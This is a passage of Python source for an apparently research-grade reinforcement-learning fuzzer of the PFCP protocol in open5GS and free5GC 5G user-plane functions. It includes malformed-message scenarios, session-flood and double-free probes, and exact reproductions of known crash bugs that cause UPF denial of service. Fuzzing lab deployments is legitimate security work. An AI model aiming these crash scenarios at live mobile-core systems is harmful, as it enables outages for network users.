                return max(candidates, key=os.path.getmtime)
            return '/tmp/open5gs-v2.7.7-logs/upf.log'
        return '/tmp/free5gc-logs/upf.log'

    # ── Properties ────────────────────────────────────────────────────────────

    @property
    def protocol_name(self) -> str:
        return 'pfcp'

    @property
    def default_port(self) -> int:
        return 8805

    # Use one stable, core-specific local UDP port across episodes.
    # LOCAL_PFCP_PORT is set per instance in __init__ according to --core.
    def get_connection_params(self) -> Dict[str, Any]:
        return {'socket_type': 'udp', 'use_ssl': False,
                'udp_local_addr': self._smf_ip,
                'udp_local_port': self.LOCAL_PFCP_PORT}

    # ── Episode management ────────────────────────────────────────────────────

    def reset_episode(self) -> None:
        self._remote_seid = 0
        self._local_seid = _FUZZ_SMF_SEID + random.randint(0, 0xFFFF)
        self._seq = random.randint(1, 0xFFFF)
        self._assoc_done = False
        self._crash_this_step = False
        self._monitor.reset_episode()

    def pre_request_snapshot(self) -> int:
        """Snapshot UPF log position before a request so compute_reward scores
        only the lines produced by THIS request (no cross-request lag)."""
        pos = self._monitor.snapshot_log_position()
        if pos == 0 and not self._warned_empty_log:
            self._warned_empty_log = True
            logger.warning("UPF log snapshot is 0 — verify the log path resolves to "
                           "a live UPF log; crash/anomaly reward depends on it.")
        return pos

    def _next_seq(self) -> int:
        seq = self._seq
        self._seq = (self._seq + 1) & 0xFFFFFF
        return seq

    # ── Semantic fields ───────────────────────────────────────────────────────

    def get_semantic_fields(self) -> List[FieldDefinition]:
        fields = [
            FieldDefinition(
                name='node_id_len_extra',
                offset=None,
                size=2,
                encoding='uint16_be',
                valid_values=[0],
                boundary_values=[50, 100, 200, 500, 1000, 0xFFFF],
                description='Extra bytes in Node ID declared length beyond actual value',
            ),
            FieldDefinition(
                name='session_seid',
                offset=None,
                size=8,
                encoding='uint64',
                valid_values=[0, _FUZZ_SMF_SEID],
                boundary_values=[0, 1, 0xFFFFFFFF, 0xFFFFFFFFFFFFFFFF],
                description='SEID in session message header',
            ),
            FieldDefinition(
                name='far_action',
                offset=None,
                size=2,
                encoding='uint16_be',
                valid_values=[_PFCP_APPLY_ACTION_FORW, _PFCP_APPLY_ACTION_DROP,
                              _PFCP_APPLY_ACTION_BUFF, _PFCP_APPLY_ACTION_NOCP],
                boundary_values=[0x0000, 0xFFFF, 0x0001, 0x00FF, 0xFF00],
                description='Apply Action IE — open5GS UINT16 (2 octets): '
                            'DROP=0x0100, FORW=0x0200, BUFF=0x0400, NOCP=0x0800',
            ),
            FieldDefinition(
                name='ohc_length',
                offset=None,
                size=2,
                encoding='uint16_be',
                valid_values=[4, 8, 10],
                boundary_values=[0, 1, 2, 3, 255, 0xFFFF],
                description='Outer Header Creation IE declared length',
            ),
            FieldDefinition(
                name='ohc_description',
                offset=None,
                size=2,
                encoding='uint16_be',
                valid_values=[0x0100, 0x0200],
                boundary_values=[0x0000, 0x0001, 0xFFFF],
                description='Outer Header Creation Description bitmask',
            ),
            FieldDefinition(
                name='sdf_flow_description_variant',
                offset=None,
                size=None,
                encoding='string',
                valid_values=['valid'],
                boundary_values=['empty', 'spaces', 'nul', 'long_tokens', 'oversized'],
                description='SDF Filter flow-description content family',
            ),
            FieldDefinition(
                name='sdf_declared_flow_len',
                offset=None,
                size=2,
                encoding='uint16_be',
                valid_values=[34],
                boundary_values=[0, 1, 2, 32, 255, 1024, 0xFFFF],
                description='Internal flow_description_len inside SDF Filter',
            ),
            FieldDefinition(
                name='ie_declared_len',
                offset=None,
                size=2,
                encoding='uint16_be',
                valid_values=[4],
                boundary_values=[0, 1, 2, 3, 5, 255, 0xFFFF],
                description='Declared length for fixed-width PFCP integer IEs',
            ),
            FieldDefinition(
                name='pdr_far_consistency_mode',
                offset=None,
                size=None,
                encoding='string',
                valid_values=['valid'],
                boundary_values=['missing_far', 'far_id_mismatch', 'zero_ids',
                                 'max_ids', 'duplicate_pdr', 'duplicate_far'],
                description='PDR/FAR consistency variant',
            ),
            FieldDefinition(
                name='pdr_count',
                offset=None,
                size=1,
                encoding='uint8',
                valid_values=[1, 2],
                boundary_values=[0, 8, 16, 255],
                description='Number of Create PDR IEs to include',
            ),
        ]
        if self._core == 'free5gc':
            fields.append(FieldDefinition(
                name='pfcp_seq_extra_bytes',
                offset=None,
                size=1,
                encoding='uint8',
                valid_values=[],
                boundary_values=[1, 2, 3, 4, 8],
                description='Extra octets inserted after the 24-bit PFCP sequence (#496)',
            ))
        return fields

    def get_mutation_values(self, field_name: str) -> List[Any]:
        return {
            'node_id_len_extra': [0, 50, 100, 200, 500, 1000, 65530],
            'session_seid':      [0, 1, _FUZZ_SMF_SEID,
                                  0xFFFFFFFF, 0xFFFFFFFFFFFFFFFF,
                                  0xDEADBEEFDEADBEEF],
            'far_action':        [_PFCP_APPLY_ACTION_FORW, _PFCP_APPLY_ACTION_DROP,
                                  _PFCP_APPLY_ACTION_BUFF, _PFCP_APPLY_ACTION_NOCP,
                                  0x0000, 0xFFFF, 0x0001, 0x00FF, 0xFF00],
            'ohc_length':        [4, 8, 10, 0, 1, 2, 3, 12, 16, 255, 65535],
            'ohc_description':   [0x0100, 0x0200, 0x0000, 0x0001, 0x0002, 0xFFFF],
            'sdf_flow_description_variant':
                                  ['valid', 'empty', 'spaces', 'nul', 'short',
                                   'invalid_keyword', 'long_tokens', 'oversized'],
            'sdf_declared_flow_len':
                                  [34, 0, 1, 2, 32, 255, 1024, 65535],
            'ie_declared_len':   [4, 0, 1, 2, 3, 5, 255, 65535],
            'pdr_far_consistency_mode':
                                  ['valid', 'missing_far', 'far_id_mismatch',
                                   'zero_ids', 'max_ids', 'duplicate_pdr',
                                   'duplicate_far'],
            'pdr_count':         [1, 2, 0, 8, 16, 255],
            'pfcp_seq_extra_bytes': [1, 2, 3, 4, 8] if self._core == 'free5gc' else [],
        }.get(field_name, [])

    def get_field_message_type(self, field_name: str) -> Optional[str]:
        """Map semantic fields to their primary carrier message type.

        This mirrors the SBI adapter style: a scenario names relevant fields,
        and each field is tied to the PFCP message where it actually appears.
        """
        return {
            'node_id_len_extra': 'assoc_setup_overflow_node_id',
            'session_seid': 'session_del_fields',
            'far_action': 'session_estab_outer_header_creation_fields',
            'ohc_length': 'session_estab_outer_header_creation_fields',
            'ohc_description': 'session_estab_outer_header_creation_fields',
            'sdf_flow_description_variant': 'session_estab_sdf_filter_fields',
            'sdf_declared_flow_len': 'session_estab_sdf_filter_fields',
            'ie_declared_len': 'heartbeat_short_integer_ie',
            'pdr_far_consistency_mode': 'session_estab_pdr_far_consistency',
            'pdr_count': 'session_estab',
            'pfcp_seq_extra_bytes': ('free5gc_heartbeat_sequence_overflow'
                                      if self._core == 'free5gc' else None),
        }.get(field_name)

    # ── Message types ─────────────────────────────────────────────────────────

    def get_message_types(self) -> List[str]:
        messages = list(_MSG_TYPES_LIST)
        if self._core == 'free5gc':
            messages.extend(_FREE5GC_CRASH_MSG_TYPES)
        return messages

    # Only these requests need the UPF-assigned SEID, learned from the preceding
    # Session Establishment Response. Deliberately keep invalid-SEID mutations
    # (session_del_fields and session_del_unknown_seid) built as before.
    _STATE_DEPENDENT_MSGS = frozenset({
        'session_mod', 'session_del', 'free5gc_session_mod_sdf_filter',
    })

    def is_state_dependent(self, message_type: str) -> bool:
        return message_type in self._STATE_DEPENDENT_MSGS

    # ── Message building ──────────────────────────────────────────────────────

    def build_message(self, message_type: str,
                      fields: Dict[str, Any],
                      payloads: Dict[str, bytes]) -> bytes:
        smf_ip  = self._smf_ip
        seq     = self._next_seq()
        seid    = int(fields.get('session_seid', self._remote_seid))
        extra   = int(fields.get('node_id_len_extra', 0))
        action  = int(fields.get('far_action', _PFCP_APPLY_ACTION_FORW))
        local   = self._local_seid
        ohc_len = int(fields.get('ohc_length', 8))
        ohc_desc = int(fields.get('ohc_description', 0x0100))
        sdf_variant = str(fields.get('sdf_flow_description_variant', 'valid'))
        sdf_len_raw = fields.get('sdf_declared_flow_len', None)
        sdf_len = int(sdf_len_raw) if sdf_len_raw is not None else None
        ie_len = int(fields.get('ie_declared_len', 4))
        consistency_mode = str(fields.get('pdr_far_consistency_mode', 'valid'))

        if message_type == 'heartbeat':
            return _heartbeat_req(seq)

        if message_type == 'assoc_setup':
            return _assoc_setup_req(smf_ip, seq)

        if message_type == 'assoc_setup_no_node_id':
            return _assoc_setup_no_node_id(seq)

        if message_type == 'assoc_setup_no_recovery_ts':
            return _assoc_setup_no_recovery_ts(smf_ip, seq)

        if message_type == 'assoc_setup_overflow_node_id':
            return _assoc_setup_overflow_node_id(extra or 200, seq)

        if message_type == 'assoc_setup_truncated_node_id':
            return _assoc_setup_truncated_node_id(seq)

        if message_type == 'assoc_setup_wrong_version':
            return _assoc_setup_wrong_version(smf_ip, seq)

        if message_type == 'assoc_setup_zero_length_node_id':
            return _zero_length_node_id(smf_ip, seq)

        if message_type == 'assoc_setup_duplicate_node_id':
            return _duplicate_node_id(smf_ip, seq)

        if message_type == 'assoc_setup_garbage_ie':
            return _assoc_setup_garbage_ie(smf_ip, seq)

        if message_type == 'assoc_update':
            return _assoc_update_req(smf_ip, seq)

        if message_type == 'assoc_release':
            return _assoc_release_req(smf_ip, seq)

        if message_type == 'session_estab':
            return _session_estab_req(smf_ip, local, seq, action=action)

        if message_type == 'session_estab_no_far':
            return _session_estab_no_far(smf_ip, local, seq)

        if message_type == 'session_estab_overflow_pdr':
            return _session_estab_overflow_pdr(smf_ip, local, extra or 300, seq)

        if message_type == 'session_estab_no_seid_flag':
            return _session_estab_no_seid_flag(smf_ip, local, seq)

        if message_type == 'session_estab_max_seid':
            return _session_estab_max_seid(smf_ip, local, seq)

        if message_type == 'session_estab_bad_cause':
            return _session_estab_bad_cause(smf_ip, local, seq)

        if message_type == 'heartbeat_short_integer_ie':
            return _heartbeat_short_integer_ie(ie_len, seq)

        if self._core == 'free5gc' and message_type == 'free5gc_heartbeat_sequence_overflow':
            return _free5gc_heartbeat_sequence_overflow(
                int(fields.get('pfcp_seq_extra_bytes', 3)), seq)

        if message_type == 'session_estab_outer_header_creation_fields':
            return _session_estab_outer_header_creation_fields(
                smf_ip, local, ohc_len, ohc_desc, action, seq)

        if message_type == 'session_estab_ohc_zero_len':
            return _session_estab_ohc_zero_len(smf_ip, local, seq)

        if message_type == 'session_estab_sdf_filter_fields':
            return _session_estab_sdf_filter_fields(
                smf_ip, local, sdf_variant, sdf_len, action, seq)

        if self._core == 'free5gc' and message_type == 'free5gc_session_estab_sdf_filter':
            return _free5gc_session_estab_sdf_filter(
                smf_ip, local, declared_flow_len=34 if sdf_len is None else sdf_len,
                seq=seq)

        if message_type == 'session_estab_pdr_far_consistency':
            return _session_estab_pdr_far_consistency(
                smf_ip, local, consistency_mode, action, seq)

        if message_type == 'session_mod':
            return _session_mod_req(smf_ip, self._remote_seid or seid, seq)

        if self._core == 'free5gc' and message_type == 'free5gc_session_mod_sdf_filter':
            return _free5gc_session_mod_sdf_filter(
                self._remote_seid or seid,
                declared_flow_len=34 if sdf_len is None else sdf_len,
                seq=seq)

        if message_type == 'session_mod_unknown_seid':
            return _session_mod_unknown_seid(smf_ip, seq)

        if message_type == 'session_del':
            return _session_del_req(self._remote_seid or seid, seq)

        if message_type == 'session_del_unknown_seid':
            return _session_del_unknown_seid(seq)

        if message_type == 'session_del_zero_seid':
            return _session_del_zero_seid(seq)

        if message_type == 'session_del_fields':
            return _session_del_fields(seid, seq)

        if message_type == 'node_report':
            return _node_report_req(smf_ip, seq)

        if message_type == 'empty_body_assoc':
            return _empty_body_msg(_MSG_ASSOC_SETUP_REQ, seq)

        if message_type == 'empty_body_session':
            return _empty_body_msg(_MSG_SESSION_ESTAB_REQ, seq)

        if message_type == 'unknown_msg_type':
            return _unknown_msg_type(seq)

        if message_type == 'truncated_header':
            return _truncated_header()

        logger.warning('Unknown PFCP message type: %s', message_type)
        return b''

    # ── Response parsing ──────────────────────────────────────────────────────

    # Reply types for well-formed PFCP requests. Match on the binary type from
    # the packet (not the scenario name), so malformed-IE variants still work.
    _EXPECTED_RESPONSES = {
        _MSG_HEARTBEAT_REQ: _MSG_HEARTBEAT_RESP,
        _MSG_ASSOC_SETUP_REQ: _MSG_ASSOC_SETUP_RESP,
        _MSG_ASSOC_UPDATE_REQ: 8,
        _MSG_ASSOC_RELEASE_REQ: 10,
        _MSG_NODE_REPORT_REQ: 13,
        _MSG_SESSION_ESTAB_REQ: _MSG_SESSION_ESTAB_RESP,
        _MSG_SESSION_MOD_REQ: 53,
        _MSG_SESSION_DEL_REQ: 55,
    }

    @staticmethod
    def _pfcp_sequence(data: bytes) -> Optional[int]:
        """Read the 24-bit PFCP sequence from a complete node/session header.

        S=0: sequence at bytes 4..6; S=1: at bytes 12..14.
        Ignore the declared PFCP payload length: fuzzed length fields need
        not equal the datagram length.
        """
        if len(data) < 4:
            return None
        offset = 12 if data[0] & 0x01 else 4
        if len(data) < offset + 4:
            return None
        return int.from_bytes(data[offset:offset + 3], 'big')

    def recv_response_for_request(self, sock: Any, request: bytes,
                                  timeout: float, buf_size: int = 4096) -> bytes:
        """Receive the PFCP reply corresponding to *request*.

        An unsolicited Heartbeat Request (or a delayed response from another
        action) must not be fed to parse_response(): it would corrupt the
        setup/SEID state and make the next deferred message use SEID=0.
        All ignored datagrams share one absolute timeout budget; no extension
        of the wait is possible even during a flood of unsolicited traffic.

        For unknown/truncated requests without a recognizable PFCP sequence,
        keep historical fuzzing behavior (return the first datagram).
        """
        if not request or len(request) < 2:
            return self.recv_data(sock, timeout=timeout, buf_size=buf_size)
        expected_type = self._EXPECTED_RESPONSES.get(request[1])
        expected_seq = self._pfcp_sequence(request)
        # Unsupported-version packets may legitimately elicit nonstandard
        # short Version Not Supported responses. Do not suppress fuzz feedback.
        version = request[0] >> 5
        if expected_type is None or expected_seq is None or version != 1:
            return self.recv_data(sock, timeout=timeout, buf_size=buf_size)

        deadline = time.monotonic() + max(0.0, timeout)
        while True:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                return b''
            data = self.recv_data(sock, timeout=remaining, buf_size=buf_size)
            if not data:
                return b''
            resp_type = data[1] if len(data) > 1 else None
            resp_seq = self._pfcp_sequence(data)
            # Type 11 is PFCP Version Not Supported Response. It is also a
            # legitimate response when the sequence number can be matched.
            if (resp_seq == expected_seq
                    and resp_type in (expected_type, 11)):
                return data
            logger.debug('Ignoring unrelated PFCP datagram: type=%s seq=%s; '
                         'expected type=%s seq=%s',
                         resp_type, resp_seq, expected_type, expected_seq)

    def parse_response(self, data: bytes) -> Dict[str, Any]:
        if not data:
            return {'type': 'no_response', 'success': False, 'error_code': None}

        if len(data) < 4:
            return {'type': 'truncated', 'success': False, 'error_code': None}

        flags    = data[0]
        msg_type = data[1]
        has_seid = bool(flags & 0x01)   # S flag is bit 1 per TS 29.244 §7.2.2

        resp_map = {
            _MSG_HEARTBEAT_REQ:  'heartbeat_req',
            _MSG_HEARTBEAT_RESP: 'heartbeat_resp',
            _MSG_ASSOC_SETUP_RESP: 'assoc_setup_resp',
            8:  'assoc_update_resp',
            10: 'assoc_release_resp',
            _MSG_SESSION_ESTAB_RESP: 'session_estab_resp',
            53: 'session_mod_resp',
            55: 'session_del_resp',
            13: 'node_report_resp',
        }
        resp_name = resp_map.get(msg_type, f'unknown_{msg_type}')

        # Extract cause and SEIDs from responses.
        # A response carries TWO distinct SEIDs: the header SEID is OUR OWN (CP)
        # SEID echoed back by the UPF so we can match the response to our session;
        # the UPF-assigned SEID to address this session later lives in the F-SEID
        # IE (UP F-SEID). Keep them apart - only the UP F-SEID is cached.
        cause = None
        header_seid = None       # echoed CP SEID (our own) - matching/diagnostics only
        remote_seid = None       # UP F-SEID from the F-SEID IE - used for later requests

        if has_seid and len(data) >= 12:
            header_seid = struct.unpack('>Q', data[4:12])[0]
            ie_offset = 16
        else:
            ie_offset = 8

        # Parse IEs to extract Cause and the UP F-SEID
        while ie_offset + 4 <= len(data):
            try:
                ie_type, ie_len = struct.unpack('>HH', data[ie_offset:ie_offset + 4])
                ie_val = data[ie_offset + 4: ie_offset + 4 + ie_len]
                if ie_type == _IE_CAUSE and ie_len >= 1:
                    cause = ie_val[0]
                if ie_type == _IE_F_SEID and ie_len >= 9 and remote_seid is None:
                    remote_seid = struct.unpack('>Q', ie_val[1:9])[0]
                ie_offset += 4 + ie_len
            except Exception:
                break

        # Cache the UPF-assigned SEID (UP F-SEID), never the echoed header SEID
        if msg_type == _MSG_SESSION_ESTAB_RESP and remote_seid:
            self._remote_seid = remote_seid
            self._assoc_done = True

        if msg_type == _MSG_ASSOC_SETUP_RESP:
            self._assoc_done = True

        success = cause in (None, 1)   # cause=1 means "request accepted"
        return {
            'type':        resp_name,
            'success':     success,
            'error_code':  cause,
            'remote_seid': remote_seid,
            'header_seid': header_seid,
            'msg_type':    msg_type,
        }

    def recv_data(self, sock: Any, timeout: float, buf_size: int = 4096) -> bytes:
        sock.settimeout(timeout)
        try:
            data, _ = sock.recvfrom(buf_size)
            return data
        except Exception:
            return b''

    # ── Reward ────────────────────────────────────────────────────────────────

    def is_interesting_response(self, response: Dict[str, Any]) -> Tuple[bool, float]:
        rtype = response.get('type', '')
        if rtype == 'no_response':
            return False, 0.0
        if rtype in ('assoc_setup_resp', 'session_estab_resp', 'session_mod_resp'):
            return True, 1.0
        if rtype.startswith('unknown_'):
            return True, 0.5
        return True, 0.3

    def compute_reward(self, response: Dict[str, Any], response_time_ms: float,
                       field_mutations: Dict[str, Any],
                       payload_injections: Dict[str, bytes],
                       log_snapshot: int = 0) -> float:
        # Authoritative crash signal for PFCP = UPF process death (UDP silence is
        # NOT). Cache the result so the env can promote it to a real counted crash
        # without a second pgrep. When down, the env applies the deduped crash
        # reward + corpus, so return 0 here to avoid double-counting.
        self._crash_this_step = self._monitor.detect_crash(force_refresh=True)
        if self._crash_this_step:
            return 0.0

        reward = 0.0

        # Log-anomaly reward, scoped to lines written SINCE the snapshot so a
        # FATAL/assert produced by THIS request is rewarded (and cannot be farmed
        # across steps — this mirrors the SBI reward-scoping architecture).
        # anomaly_score already weights fatal/assert lines near 1.0.
        if log_snapshot > 0:
            new_lines = self._monitor.lines_since_snapshot(log_snapshot)
            score = self._monitor.anomaly_score(lines=new_lines)
            if score > 0:
                reward += min(score * 60.0, 60.0)

        rtype = response.get('type', 'no_response')

        # No reply is NORMAL for malformed PFCP over UDP — no silence-farming bonus.
        if rtype in ('no_response', 'closed'):
            return reward - 1.0

        # Base reward for getting a real PFCP response
        reward += 5.0

        # Higher value for deep-path responses
        if rtype == 'assoc_setup_resp':
            reward += 15.0
            self._assoc_done = True
        elif rtype == 'session_estab_resp':
            reward += 25.0
        elif rtype == 'session_mod_resp':
            reward += 20.0
        elif rtype == 'session_del_resp':
            reward += 10.0
        elif rtype == 'node_report_resp':
            reward += 12.0
        elif rtype.startswith('unknown_'):
            reward += 8.0   # server processed an unknown message type

        # Slow response bonus (possible resource exhaustion)
        if response_time_ms > 200:
            reward += 20.0
        elif response_time_ms > 100:
            reward += 10.0

        # Bonus when mutations yielded a success (deeper path was reached)
        if response.get('success') and field_mutations:
            reward += 3.0 * len(field_mutations)

        return reward

    # ── State transitions ─────────────────────────────────────────────────────

    def get_state_transitions(self) -> List[StateTransition]:
        return [
            StateTransition(
                'pfcp_normal_flow',
                ['assoc_setup', 'session_estab', 'session_del'],
                'Valid Association → Session Establish → Delete (normal CP/UP lifecycle)',
                is_valid=True,
            ),
            StateTransition(
                'pfcp_assoc_then_mod',
                ['assoc_setup', 'session_estab', 'session_mod', 'session_del'],
                'Valid session with modification',
                is_valid=True,
            ),
            StateTransition(
                'session_before_assoc',
                ['session_estab'],
                'Session Establishment without prior Association (state machine attack)',
                is_valid=False,
            ),
            StateTransition(
                'del_before_estab',
                ['session_del'],
                'Session Deletion with no prior Establishment',
                is_valid=False,
            ),
            StateTransition(
                'double_assoc',
                ['assoc_setup', 'assoc_setup'],
                'Two Association Setup Requests — duplicate peer handling',
                is_valid=False,
            ),
            StateTransition(
                'overflow_after_assoc',
                ['assoc_setup', 'assoc_setup_overflow_node_id'],
                'Valid association then Node ID overflow (state = associated, crash probe)',
                is_valid=False,
            ),
            StateTransition(
                'session_flood',
                ['assoc_setup'] + ['session_estab'] * 8,
                'Association then flood 8 Session Establishments (table exhaustion)',
                is_valid=False,
            ),
            StateTransition(
                'release_after_overflow',
                ['assoc_setup_overflow_node_id', 'assoc_release'],
                'Overflow Setup followed immediately by Release (double-free probe)',
                is_valid=False,
            ),
        ]

    # ── Scenarios ─────────────────────────────────────────────────────────────

    def get_scenarios(self) -> List[FuzzScenario]:
        scenarios = [
            FuzzScenario(
                name='pfcp_fuzz_assoc_node_id',
                target_api='PFCP_NODE',
                setup_messages=[],
                fuzz_message='assoc_setup_overflow_node_id',
                description='Association Setup with oversized Node ID IE — '
                            'heap overflow in ogs_pfcp_extract_node_id() (open5GS #2893)',
                relevant_fields=['node_id_len_extra'],
            ),
            FuzzScenario(
                name='pfcp_fuzz_assoc_missing_ie',
                target_api='PFCP_NODE',
                setup_messages=[],
                fuzz_message='assoc_setup_no_node_id',
                description='Association Setup without Node ID — '
                            'nil deref in free5GC HandlePfcpAssociationSetupRequest',
            ),
            FuzzScenario(
                name='pfcp_fuzz_session_pdr_overflow',
                target_api='PFCP_SESSION',
                setup_messages=['assoc_setup'],
                fuzz_message='session_estab_overflow_pdr',
                description='Session Establishment with oversized Create PDR IE — '
                            'ogs_pkbuf_pull assertion failure (open5GS #2895)',
                relevant_fields=['node_id_len_extra'],
            ),
            FuzzScenario(
                name='pfcp_fuzz_session_no_far',
                target_api='PFCP_SESSION',
                setup_messages=['assoc_setup'],
                fuzz_message='session_estab_no_far',
                description='Session Establishment missing Create FAR — '
                            'exercises mandatory IE validation path',
            ),
            FuzzScenario(
                name='pfcp_fuzz_session_before_assoc',
                target_api='PFCP_SESSION',
                setup_messages=[],
                fuzz_message='session_estab',
                description='Session Establishment sent without prior Association — '
                            'UPF has no CP peer record; tests out-of-order handling',
            ),
            FuzzScenario(
                name='pfcp_fuzz_del_unknown_seid',
                target_api='PFCP_SESSION',
                setup_messages=['assoc_setup', 'session_estab'],
                fuzz_message='session_del_unknown_seid',
                description='Session Deletion with unknown SEID after valid establishment',
                relevant_fields=[],
            ),
            FuzzScenario(
                name='pfcp_fuzz_assoc_garbage_ie',
                target_api='PFCP_NODE',
                setup_messages=[],
                fuzz_message='assoc_setup_garbage_ie',
                description='Association Setup with trailing garbage IE (type=0xFFFF) — '
                            'exercises IE parser robustness past end of valid IEs',
            ),
            FuzzScenario(
                name='pfcp_fuzz_far_action_boundary',
                target_api='PFCP_SESSION',
                setup_messages=['assoc_setup'],
                fuzz_message='session_estab',
                description='Session Establishment with boundary Apply Action values — '
                            '0x00=no action, 0xFF=all bits set; tests action mask validation',
                relevant_fields=['far_action'],
            ),
            # ── PFCP guided IE-level scenarios ───────────────────────────────────
            FuzzScenario(
                name='pfcp_fuzz_outer_header_creation_fields',
                target_api='PFCP_SESSION',
                setup_messages=['assoc_setup'],
                fuzz_message='session_estab_outer_header_creation_fields',
                description='Guided PFCP mutation of FAR/ForwardingParameters/'
                            'OuterHeaderCreation fields. RL chooses length, description '
                            'and FAR action instead of replaying one exact PoC.',
                relevant_fields=['ohc_length', 'ohc_description', 'far_action'],
            ),
            FuzzScenario(
                name='pfcp_fuzz_sdf_filter_fields',
                target_api='PFCP_SESSION',
                setup_messages=['assoc_setup'],
                fuzz_message='session_estab_sdf_filter_fields',
                description='Guided PFCP mutation of Create PDR / PDI / SDF Filter. '
                            'RL chooses flow-description variant and declared length.',
                relevant_fields=['sdf_flow_description_variant',
                                  'sdf_declared_flow_len', 'far_action'],
            ),
            FuzzScenario(
                name='pfcp_fuzz_short_integer_ie',
                target_api='PFCP_NODE',
                setup_messages=[],
                fuzz_message='heartbeat_short_integer_ie',
                description='Guided TLV mutation for fixed-width integer IEs. '
                            'Recovery Time Stamp is used as a carrier; RL chooses '
                            'the declared IE length (#4568 family).',
                relevant_fields=['ie_declared_len'],
            ),
            FuzzScenario(
                name='pfcp_fuzz_pdr_far_consistency',
                target_api='PFCP_SESSION',
                setup_messages=['assoc_setup'],
                fuzz_message='session_estab_pdr_far_consistency',
                description='Guided consistency mutation between Create PDR and Create FAR: '
                            'missing FAR, mismatched IDs, zero/max IDs and duplicates.',
                relevant_fields=['pdr_far_consistency_mode', 'far_action'],
            ),

            FuzzScenario(
                name='pfcp_fuzz_session_delete_state',
                target_api='PFCP_SESSION',
                setup_messages=['assoc_setup', 'session_estab'],
                fuzz_message='session_del',
                description='Guided PFCP session deletion probe after valid establishment. '
                            'Useful for #2643-style leak/state cleanup testing, but it '
                            'requires memory/RSS or Valgrind-style monitoring to confirm leaks.',
                relevant_fields=[],
            ),
            FuzzScenario(
                name='pfcp_fuzz_session_delete_seid_boundary',
                target_api='PFCP_SESSION',
                setup_messages=['assoc_setup', 'session_estab'],
                fuzz_message='session_del_fields',
                description='PFCP Session Deletion with a fuzzed SEID after a valid '
                            'establishment. The mutated SEID goes straight on the wire '
                            '(invalid / out-of-domain SEID against a live session).',
                relevant_fields=['session_seid'],
            ),

            # ── Exact known-bug calibration scenarios ─────────────────────────────
            FuzzScenario(
                name='known_4423_ohc_zero_len',
                target_api='PFCP_SESSION',
                setup_messages=['assoc_setup'],
                fuzz_message='session_estab_ohc_zero_len',
                description='Exact Open5GS #4423 calibration: OuterHeaderCreation IE '
                            'length=0 inside FAR/ForwardingParameters. Expected effect: '
                            'UPF SIGABRT / DoS.',
                relevant_fields=[],
            ),
        ]
        if self._core == 'free5gc':
            # Crash-path regression and exploration actions ONLY for free5GC.
            # The all-core guided SDF scenario already exists and stays intact.
            scenarios.extend([
                FuzzScenario(
                    name='free5gc_1245_sdf_establishment_crash',
                    target_api='PFCP_SESSION',
                    setup_messages=['assoc_setup'],
                    fuzz_message='free5gc_session_estab_sdf_filter',
                    description='free5GC #1245: one-byte SDF Flow Description with '
                                'inconsistent declared length in Session Establishment',
                    relevant_fields=['sdf_declared_flow_len'],
                ),
                FuzzScenario(
                    name='free5gc_746_sdf_modification_crash',
                    target_api='PFCP_SESSION',
                    setup_messages=['assoc_setup', 'session_estab'],
                    fuzz_message='free5gc_session_mod_sdf_filter',
                    description='free5GC #746: SDF Filter length mismatch in '
                                'Session Modification. Requires the UPF-assigned '
                                'SEID; prebuilt sequences currently limit reachability.',
                    relevant_fields=['sdf_declared_flow_len'],
                ),
                FuzzScenario(
                    name='free5gc_731_huge_seid_deletion_crash',
                    target_api='PFCP_SESSION',
                    setup_messages=['assoc_setup'],
                    fuzz_message='session_del_fields',
                    description='free5GC #731: deletion with out-of-range SEID, '
                                'including max uint64 (reported on v4.0.1)',
                    relevant_fields=['session_seid'],
                ),
                FuzzScenario(
                    name='free5gc_496_sequence_overflow_crash',
                    target_api='PFCP_NODE',
                    setup_messages=['assoc_setup'],
                    fuzz_message='free5gc_heartbeat_sequence_overflow',
                    description='free5GC #496: malformed PFCP Heartbeat sequence '
                                'boundary, with extra octets after the 24-bit field',
                    relevant_fields=['pfcp_seq_extra_bytes'],
                ),
            ])
        return scenarios

    # ── Payload targets ───────────────────────────────────────────────────────

    def get_payload_targets(self) -> List[PayloadTarget]:
        return [
            PayloadTarget('raw_ie', 'pfcp_ie', max_size=1024, encoding='bytes'),
        ]

    def get_priority_payload_types(self) -> List[str]:
        return ['buffer_overflow', 'null_injection', 'special_chars']

    # ── Observation ───────────────────────────────────────────────────────────

    def get_observation_size(self) -> int:
        return len(_RESP_TYPES) + len(self.get_message_types()) + 6

    def encode_observation(self, fields: Dict[str, Any],
                           response_history: List[str],
                           counters: Dict[str, int],
                           step: int, max_steps: int) -> List[float]:
        import numpy as np
        obs = np.zeros(self.get_observation_size(), dtype=np.float32)

        # Response type one-hot (first len(_RESP_TYPES) slots)
        last_resp = response_history[-1] if response_history else 'no_response'
        if last_resp in _RESP_TYPES:
            obs[_RESP_TYPES.index(last_resp)] = 1.0

        offset = len(_RESP_TYPES)

        # Message type history (last 5, normalised)
        for i, resp in enumerate(response_history[-5:]):
            if resp in _RESP_TYPES:
                obs[offset + i] = _RESP_TYPES.index(resp) / len(_RESP_TYPES)
        offset += len(self.get_message_types())

        # State flags
        obs[offset]     = float(self._assoc_done)
        obs[offset + 1] = float(self._remote_seid > 0)
        obs[offset + 2] = min(counters.get('successes', 0) / 20.0, 1.0)
        obs[offset + 3] = min(counters.get('crashes', 0) / 5.0, 1.0)
        obs[offset + 4] = min(counters.get('hangs', 0) / 10.0, 1.0)
        obs[offset + 5] = step / max(max_steps, 1)

        return obs.tolist()

    # ── Health check ──────────────────────────────────────────────────────────

    def check_health(self, host: str, port: int,
                     timeout: float = 5.0) -> HealthCheckResult:
        # The target host is the UPF, not our CP address.  In particular,
        # checking health must never rewrite the advertised/local SMF IP.
        # Authoritative liveness = UPF process, not UDP reachability. A dead UPF
        # and a live-but-silent UPF look identical over UDP, so the process check
        # is what lets the env distinguish a crash (process_alive=False) from
        # ordinary silence.  force_refresh=True bypasses the k8s pod-info cache so
        # this crash-confirmation read reflects state AFTER the current request,
        # not a snapshot taken before it (which would mis-attribute the crash).
        if not self._monitor.is_alive('UPF', force_refresh=True):
            return HealthCheckResult(
                is_healthy=False,
                latency_ms=0.0,
                error='UPF process not running',
                details={'process_alive': False},
            )

        # Process alive → probe PFCP for latency, but never report the UPF as down
        # just because UDP is silent (silence is normal for malformed input).
        t0 = time.monotonic()
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            # Use an independent ephemeral health-probe socket.  Never bind
            # to the training socket's CP IP:port with SO_REUSEPORT: doing so
            # could consume a response intended for a fuzzing action.
            sock.bind((self._smf_ip, 0))
            probe_timeout = min(timeout, 0.5)
